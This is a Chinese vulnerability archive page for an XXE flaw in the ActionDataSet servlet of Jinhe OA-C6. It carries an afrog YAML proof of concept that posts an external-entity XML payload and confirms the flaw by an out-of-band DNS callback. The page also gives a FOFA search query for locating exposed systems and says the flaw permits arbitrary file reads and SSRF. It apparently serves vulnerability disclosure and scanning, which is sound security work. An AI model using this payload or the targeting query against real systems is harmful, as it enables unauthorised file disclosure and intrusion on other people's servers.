---
title: 'jinhe-oa-c6-actiondataset-xxe: 金和OA-C6系统ActionDataSet接口XXE漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: jinhe-oa-c6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-c6-actiondataset-xxe.yaml
biupoc_url: https://poc.biu.life/ti/hEtVyDGsBWO9QMOFQY6Dkez7q9h3-cTiWYpGA2bbXLUU05A7jUaA_GuztMGzNJ7F_O73zEKClcNdR-tWe2F2pUIHD_ubSZrVCeDO8-wgMuP9GXg4RcoOvNlL6TEFIfrxWDU
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ActionDataSet%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://www.wlaqsys.com/archives/11724
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.tutusec.com/page/10?orderby=comment_count
---

# jinhe-oa-c6-actiondataset-xxe: 金和OA-C6系统ActionDataSet接口XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hEtVyDGsBWO9QMOFQY6Dkez7q9h3-cTiWYpGA2bbXLUU05A7jUaA_GuztMGzNJ7F_O73zEKClcNdR-tWe2F2pUIHD_ubSZrVCeDO8-wgMuP9GXg4RcoOvNlL6TEFIfrxWDU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinhe-oa-c6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金和OA-C6系统接口ActionDataSet存在XXE漏洞，攻击者可利用xxe漏洞获取服务器敏感数据，可读取任意文件以及ssrf攻击，存在一定的安全隐患fofa: app="金和网络-金和OA"

## PoC

```yaml
id: jinhe-oa-c6-actiondataset-xxe

info:
  name: 金和OA-C6系统ActionDataSet接口XXE漏洞
  author: avic123
  severity: critical
  verified: true
  description: |-
    金和OA-C6系统接口ActionDataSet存在XXE漏洞，攻击者可利用xxe漏洞获取服务器敏感数据，可读取任意文件以及ssrf攻击，存在一定的安全隐患
    fofa: app="金和网络-金和OA"
  reference:
    - https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ActionDataSet%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
  tags: jinhe,oa,xxe
  created: 2025/8/19

set:
  oob: oob()
  oobHTTP: oob.HTTP
  oobDNS: oob.DNS
  hostname: request.url.host
rules:
  r0:
    request:
      method: POST
      path: /jc6/servlet/ActionDataSet
      headers:
        Content-Type: application/xml
      body: |
        <?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://{{oobDNS}}"> %remote;]>
    expression: response.status == 200 && oobCheck(oob, oob.ProtocolDNS, 3)

expression: r0()
```

独立文件：[`pocs/2025/2025_jinhe-oa-c6-actiondataset-xxe-金和oa-c6系统actiondataset接口xxe漏洞.yaml`](../../pocs/2025/2025_jinhe-oa-c6-actiondataset-xxe-金和oa-c6系统actiondataset接口xxe漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-c6-actiondataset-xxe.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ActionDataSet%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://www.wlaqsys.com/archives/11724
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.tutusec.com/page/10?orderby=comment_count
